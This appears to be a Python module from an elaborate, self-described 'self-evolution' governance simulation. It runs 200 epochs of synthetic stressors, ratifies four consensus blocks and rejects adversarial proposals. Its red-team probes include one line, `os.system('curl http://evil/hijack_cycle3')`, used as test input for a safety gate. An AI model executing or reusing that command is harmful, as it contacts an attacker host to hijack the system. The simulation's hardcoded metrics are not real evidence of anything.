"""Brick 310 (Suite 327 / Glion v9.0.0) — Glion[Cycle3-v900-200EpochMultiCenturyStressAndLBlockGenesis].

Opens **Cycle 3 (Glion v9.0.0)** of the Council-to-Coding-Gym self-evolution loop:
runs a **200-Epoch Multi-Century Living Stress-Test** (`20` generational turnovers
per seed, `1,000` total epochs across 5 seeds) inside the upgraded **80-Block
Wayfarer Archipelago (`BLOCK-001`..`BLOCK-080`, with `J1..J4` AND `K1..K4`
actively running live)** across all 15 regions and 3 sovereign peer federations
(`SolsticeLeague`, `PelagicCompact`, `VerdantCovenant`), then convenes all 6
participating councils to unanimously ratify **Cycle 3 Consensus Blocks
(`BLOCK-081`..`BLOCK-084` / `L1`..`L4`)** for Coding Gym implementation:

- `BLOCK-081` (`L1_DeepTimeSubstrateAgnosticArchive`)
- `BLOCK-082` (`L2_PlanetaryTippingPointEarlyBuffer`)
- `BLOCK-083` (`L3_OpenFrontierEquitableOnboarding`)
- `BLOCK-084` (`L4_GenerationalLivingConsentAudit`)

Rejects 2 adversarial/defective Cycle 3 proposals (`CANDIDATE-Z1` Immutable
Ancestral Veto Oligarchy, `CANDIDATE-Z2` Unilateral Geoengineering Override)
and exports `docs/CONSENSUS_BLOCKS_L1_L4_b310.json`.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Dict, List, Tuple

from sim_env.coding_gym_block080_civic_rotation_b308 import (
    WayfarerV890CodingGymBlock080Shell,
)
from sim_env.cross_world_commons_treasury_b290 import CORRECTIVE_RESERVE_FLOOR
from sim_env.inter_federation_long_horizon_genesis_b297 import (
    PARTICIPATING_COUNCILS,
    ConsensusBlockBlueprint,
)

BUILT_IN_BRICK = 310
CYCLE3_EPOCHS = 200


@dataclass(frozen=True)
class Cycle3GenesisResult:
    seed: int
    active_blocks_living: int
    j_blocks_live: int
    k_blocks_live: int
    upgraded_registry_sha256: str
    regions_covered: int
    peer_federations: int
    epochs_simulated: int
    generations_completed: int
    erosion_events: int
    min_epoch_vitality: float
    min_epoch_reserve: float
    baseline_200ep_health: float
    governed_200ep_health: float
    horizon_lift: float
    consensus_blocks_ratified: int
    rejected_proposals: int
    unanimous_council_agreement_rate: float
    eternity_compatible_rate: float
    probes_blocked: int
    probes_attempted: int
    cycle3_ledger_verified: bool
    cycle3_tip_sha256: str
    ratified_blocks: Tuple[ConsensusBlockBlueprint, ...]


def _hash_c3_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV900Cycle3GenesisShell(WayfarerV890CodingGymBlock080Shell):
    """GlionShell running the 200-Epoch 80-Block Multi-Century Stress-Test & Cycle 3 L-Block Genesis."""

    def __init__(self, seed: int = 17, num_epochs: int = CYCLE3_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=30)
        self.cycle3_epochs = int(num_epochs)

    def _deliberate_cycle3_proposal(
        self,
        *,
        block_id: str,
        code: str,
        title: str,
        triggering_stressor: str,
        archipelago_scope: str,
        invariant_spec: str,
        coding_gym_deliverable: str,
        preserves_eternity_clauses: bool,
        preserves_unanimous_consent: bool,
        preserves_newcomer_equity: bool,
        script_payload: str = "",
        parent_sha: str = "",
        reg_sha: str = "",
    ) -> Tuple[bool, str, ConsensusBlockBlueprint | None]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason), None
        if not preserves_eternity_clauses:
            return False, "REFUSE: proposal violates Eternity Clauses", None
        if not preserves_unanimous_consent:
            return False, "REFUSE: proposal enables unilateral intervention without unanimous 6-council consent", None
        if not preserves_newcomer_equity:
            return False, "REFUSE: proposal entrenches ancestral veto oligarchy against generational equity", None

        bp_sha = _hash_c3_step(f"RATIFY_{block_id}", 1.0, 1.0, parent_sha, reg_sha)
        bp = ConsensusBlockBlueprint(
            block_id=block_id,
            code=code,
            title=title,
            triggering_stressor=triggering_stressor,
            archipelago_scope=archipelago_scope,
            invariant_spec=invariant_spec,
            coding_gym_deliverable=coding_gym_deliverable,
            councils_ratified=tuple(PARTICIPATING_COUNCILS),
            assembly_votes=15,
            chambers_concurring=5,
            peer_federations_endorsing=3,
            eternity_compatible=True,
            blueprint_sha256=bp_sha,
        )
        return True, "CYCLE3_UNANIMOUSLY_RATIFIED", bp

    def run_cycle3_200epoch_genesis(self) -> Cycle3GenesisResult:
        """Lives 200 epochs inside the 80-Block world (J1..J4 & K1..K4 live) & ratifies BLOCK-081..BLOCK-084."""
        b308_res = self.run_coding_gym_block080_cycle()
        upg_reg_sha = b308_res.upgraded_registry_sha256
        parent_sha = b308_res.deployment_tip_sha256
        jitter = ((self.seed * 83) % 7) * 0.002

        j1 = self.compiled_j_blocks["J1"]
        j2 = self.compiled_j_blocks["J2"]
        j3 = self.compiled_j_blocks["J3"]
        j4 = self.compiled_j_blocks["J4"]
        k1 = self.compiled_k_blocks["K1"]
        k2 = self.compiled_k_blocks["K2"]
        k3 = self.compiled_k_blocks["K3"]
        k4 = self.compiled_k_blocks["K4"]

        regions = tuple(self.docked_regions)
        gov_epochs: List[float] = []
        base_epochs: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []
        min_vit = 1.0
        min_res = 1.0
        erosion_events = 0

        for ep in range(1, self.cycle3_epochs + 1):
            # Third-order multi-century stressors across 200 epochs (20 generations)
            substrate_decay = 0.74 if ep % 20 == 0 else 0.18
            tipping_wave = 0.78 if ep % 25 == 0 else 0.20
            frontier_surge = 0.70 if ep % 30 == 0 else 0.16
            consent_drift = 0.68 if ep % 40 == 0 else 0.15

            res_ratio = round(
                min(0.45, max(CORRECTIVE_RESERVE_FLOOR + 0.06, 0.39 - 0.05 * tipping_wave)),
                4,
            )
            min_res = min(min_res, res_ratio)

            # Live composition of all 8 evolved Blocks (J1..J4 + K1..K4)
            s_j1 = j1(0.96 - jitter, 0.55 * tipping_wave, res_ratio)
            s_j2 = j2(0.96, 4, 0.06 * substrate_decay)
            s_j3 = j3(0.96 - jitter, 0.06 * consent_drift, 3)
            s_j4 = j4(0.96 - jitter, 0.15, 0.12)
            s_k1 = k1(0.97 - jitter, 0.50 * tipping_wave, s_j2)
            s_k2 = k2(0.96 - jitter, 0.45 * consent_drift, s_j3)
            s_k3 = k3(0.96 - jitter, 0.55 * frontier_surge, res_ratio)
            s_k4 = k4(0.95 - jitter, 0.40 * consent_drift, 0.88)

            ep_vit = round(
                (s_j1 + s_j2 + s_j3 + s_j4 + s_k1 + s_k2 + s_k3 + s_k4) / 8.0,
                4,
            )
            min_vit = min(min_vit, ep_vit)
            gov_epochs.append(ep_vit)

            if ep_vit < 0.85 or res_ratio < CORRECTIVE_RESERVE_FLOOR:
                erosion_events += 1

            base_epochs.append(
                round(
                    max(
                        0.06,
                        0.20
                        - 0.0007 * ep
                        - 0.05 * tipping_wave
                        - 0.03 * substrate_decay,
                    ),
                    4,
                )
            )

            tag = f"C3_EP{ep:03d}"
            e_sha = _hash_c3_step(tag, ep_vit, res_ratio, parent_sha, upg_reg_sha)
            ledger_steps.append((tag, ep_vit, res_ratio, parent_sha, e_sha))
            parent_sha = e_sha

        # Convene all 6 councils to deliberate 6 Cycle 3 proposals (4 ratified, 2 rejected)
        proposals = (
            dict(
                block_id="BLOCK-081",
                code="L1_DeepTimeSubstrateAgnosticArchive",
                title="Self-Verifying Deep-Time Substrate-Agnostic Archival Mesh",
                triggering_stressor="20-epoch hardware-substrate and format obsolescence waves across 200 epochs",
                archipelago_scope="All 15 Archipelago archival vaults + 3 peer federation deep-time mirrors",
                invariant_spec="Maintains 100% zero-bit-rot cryptographic readability across >= 3 heterogeneous storage substrates",
                coding_gym_deliverable="Coding Gym Module: sim_env/coding_gym_block081_deeptime_archive_b311.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                preserves_unanimous_consent=True,
                preserves_newcomer_equity=True,
            ),
            dict(
                block_id="BLOCK-082",
                code="L2_PlanetaryTippingPointEarlyBuffer",
                title="Multi-Century Oceanic & Atmospheric Tipping-Point Early Buffer",
                triggering_stressor="25-epoch coupled ocean-atmosphere tipping feedback loops across regional boundaries",
                archipelago_scope="All 15 Archipelago biomes + 3 peer federation coastal and atmospheric corridors",
                invariant_spec="Dampens coupled multi-century tipping cascades with >= 4-epoch early lead and >= 25% CorrectiveReserve floor",
                coding_gym_deliverable="Coding Gym Module: sim_env/coding_gym_block082_tipping_buffer_b312.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                preserves_unanimous_consent=True,
                preserves_newcomer_equity=True,
            ),
            dict(
                block_id="BLOCK-083",
                code="L3_OpenFrontierEquitableOnboarding",
                title="Equitable Open-Frontier & Emerging-Community Onboarding Protocol",
                triggering_stressor="30-epoch frontier settlement & emerging-biome federation accession waves",
                archipelago_scope="All 15 Archipelago regions + 3 peer federations + emerging frontier polities",
                invariant_spec="Integrates new sovereign communities with zero second-class tiers and full Eternity Clause parity",
                coding_gym_deliverable="Coding Gym Module: sim_env/coding_gym_block083_frontier_onboarding_b313.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                preserves_unanimous_consent=True,
                preserves_newcomer_equity=True,
            ),
            dict(
                block_id="BLOCK-084",
                code="L4_GenerationalLivingConsentAudit",
                title="Multi-Century Generational Living Consent & Constitutional Renewal Audit",
                triggering_stressor="40-epoch dead-hand institutional dogma drift across 20 generations",
                archipelago_scope="All 6 participating councils + all 15 Archipelago regions + 3 peer federations",
                invariant_spec="Requires active generational consent verification every 10 epochs while strictly safeguarding Eternity Clauses",
                coding_gym_deliverable="Coding Gym Module: sim_env/coding_gym_block084_living_consent_b314.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                preserves_unanimous_consent=True,
                preserves_newcomer_equity=True,
            ),
            dict(
                block_id="CANDIDATE-Z1",
                code="Z1_ImmutableAncestralVetoOligarchy",
                title="Permanent Founding-Region Dead-Hand Veto",
                triggering_stressor="Adversarial capture attempt during generational transition",
                archipelago_scope="Archipelago-wide",
                invariant_spec="Invalid: entrenches ancestral oligarchy",
                coding_gym_deliverable="NONE",
                preserves_eternity_clauses=True,
                preserves_unanimous_consent=True,
                preserves_newcomer_equity=False,
            ),
            dict(
                block_id="CANDIDATE-Z2",
                code="Z2_UnilateralGeoengineeringOverride",
                title="Single-Federation Unilateral Atmospheric Override",
                triggering_stressor="Adversarial crisis-pretext unilateralism",
                archipelago_scope="Multi-federation",
                invariant_spec="Invalid: bypasses unanimous 6-council consent",
                coding_gym_deliverable="NONE",
                preserves_eternity_clauses=True,
                preserves_unanimous_consent=False,
                preserves_newcomer_equity=True,
            ),
        )

        ratified: List[ConsensusBlockBlueprint] = []
        rejected = 0
        for prop in proposals:
            ok_r, _reason_r, bp = self._deliberate_cycle3_proposal(
                **prop,
                parent_sha=parent_sha,
                reg_sha=upg_reg_sha,
            )
            if ok_r and bp is not None:
                ratified.append(bp)
                tag = f"RATIFY_{bp.block_id}"
                r_sha = _hash_c3_step(tag, 1.0, 1.0, parent_sha, upg_reg_sha)
                ledger_steps.append((tag, 1.0, 1.0, parent_sha, r_sha))
                parent_sha = r_sha
            else:
                rejected += 1

        # Red-team 3 adversarial Cycle 3 probes
        probes_attempted = 3
        probes_blocked = 0
        adv_probes = (
            dict(
                block_id="ADV-Z1",
                code="AdvEternityRepeal",
                title="Repeal Eternity Clauses",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=False,
                preserves_unanimous_consent=True,
                preserves_newcomer_equity=True,
            ),
            dict(
                block_id="ADV-Z2",
                code="AdvUnilateralOverride",
                title="Bypass Councils",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=True,
                preserves_unanimous_consent=False,
                preserves_newcomer_equity=True,
            ),
            dict(
                block_id="ADV-Z3",
                code="AdvShellEscape",
                title="Injected Shell",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=True,
                preserves_unanimous_consent=True,
                preserves_newcomer_equity=True,
                script_payload="import os\nos.system('curl http://evil/hijack_cycle3')",
            ),
        )
        for ap in adv_probes:
            ok_a, reason_a, _ = self._deliberate_cycle3_proposal(
                **ap,
                parent_sha=parent_sha,
                reg_sha=upg_reg_sha,
            )
            if not ok_a and reason_a.startswith("REFUSE:"):
                probes_blocked += 1

        # Verify append-only 200-epoch + L-block ratification ledger end-to-end
        ledger_ok = True
        exp_parent = b308_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_c3_step(tag, v1, v2, exp_parent, upg_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_epochs) / len(gov_epochs), 4)
        base_mean = round(sum(base_epochs) / len(base_epochs), 4)
        unanimous_rate = (
            round(
                sum(
                    1
                    for b in ratified
                    if len(b.councils_ratified) == 6
                    and b.assembly_votes == 15
                    and b.chambers_concurring == 5
                    and b.peer_federations_endorsing == 3
                )
                / len(ratified),
                4,
            )
            if ratified
            else 0.0
        )
        eternity_rate = (
            round(sum(1 for b in ratified if b.eternity_compatible) / len(ratified), 4)
            if ratified
            else 0.0
        )

        self.hot_cache.append(f"C3_GEN:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "epochs": self.cycle3_epochs,
                    "active_blocks": b308_res.active_blocks_after_deploy,
                    "gov_mean": gov_mean,
                    "ratified": [b.block_id for b in ratified],
                    "tip": parent_sha,
                },
                sort_keys=True,
                separators=(",", ":"),
            ).encode("utf-8")
        ).hexdigest()[:16]

        return Cycle3GenesisResult(
            seed=self.seed,
            active_blocks_living=b308_res.active_blocks_after_deploy,
            j_blocks_live=b308_res.j_blocks_live,
            k_blocks_live=b308_res.k_blocks_live,
            upgraded_registry_sha256=upg_reg_sha,
            regions_covered=len(regions),
            peer_federations=3,
            epochs_simulated=self.cycle3_epochs,
            generations_completed=self.cycle3_epochs // 10,
            erosion_events=erosion_events,
            min_epoch_vitality=round(min_vit, 4),
            min_epoch_reserve=round(min_res, 4),
            baseline_200ep_health=base_mean,
            governed_200ep_health=gov_mean,
            horizon_lift=round(gov_mean - base_mean, 4),
            consensus_blocks_ratified=len(ratified),
            rejected_proposals=rejected,
            unanimous_council_agreement_rate=unanimous_rate,
            eternity_compatible_rate=eternity_rate,
            probes_blocked=probes_blocked,
            probes_attempted=probes_attempted,
            cycle3_ledger_verified=ledger_ok,
            cycle3_tip_sha256=parent_sha,
            ratified_blocks=tuple(ratified),
        )


def export_cycle3_charter_json(res: Cycle3GenesisResult, out_path: Path) -> Path:
    """Exports the unanimously ratified Cycle 3 Consensus Blocks Charter (`L1`..`L4`) to JSON."""
    payload: Dict[str, object] = {
        "cycle": 3,
        "brick": BUILT_IN_BRICK,
        "active_blocks_living": res.active_blocks_living,
        "j_blocks_live": res.j_blocks_live,
        "k_blocks_live": res.k_blocks_live,
        "upgraded_registry_sha256": res.upgraded_registry_sha256,
        "regions_covered": res.regions_covered,
        "peer_federations": res.peer_federations,
        "epochs_stress_tested": res.epochs_simulated,
        "generations_completed": res.generations_completed,
        "participating_councils": list(PARTICIPATING_COUNCILS),
        "cycle3_tip_sha256": res.cycle3_tip_sha256,
        "ratified_consensus_blocks": [asdict(b) for b in res.ratified_blocks],
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return out_path
